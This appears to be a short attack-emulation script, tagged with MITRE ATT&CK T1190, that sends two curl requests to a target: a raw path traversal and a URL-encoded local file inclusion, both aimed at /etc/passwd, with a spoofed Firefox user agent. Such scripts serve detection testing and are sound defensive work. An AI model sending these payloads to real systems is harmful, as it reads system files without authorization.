# id: T1190-path-traversal
# attack: T1190
# tactic: initial-access
# name: Path traversal / LFI đọc /etc/passwd
# executor: attacker
UA="Mozilla/5.0 (X11; Linux x86_64; rv:128.0) Gecko/20100101 Firefox/128.0"
curl -s -o /dev/null -A "$UA" --path-as-is "http://$TARGET/../../../../etc/passwd"
curl -s -o /dev/null -A "$UA" "http://$TARGET/index.php?page=..%2f..%2f..%2f..%2fetc%2fpasswd"
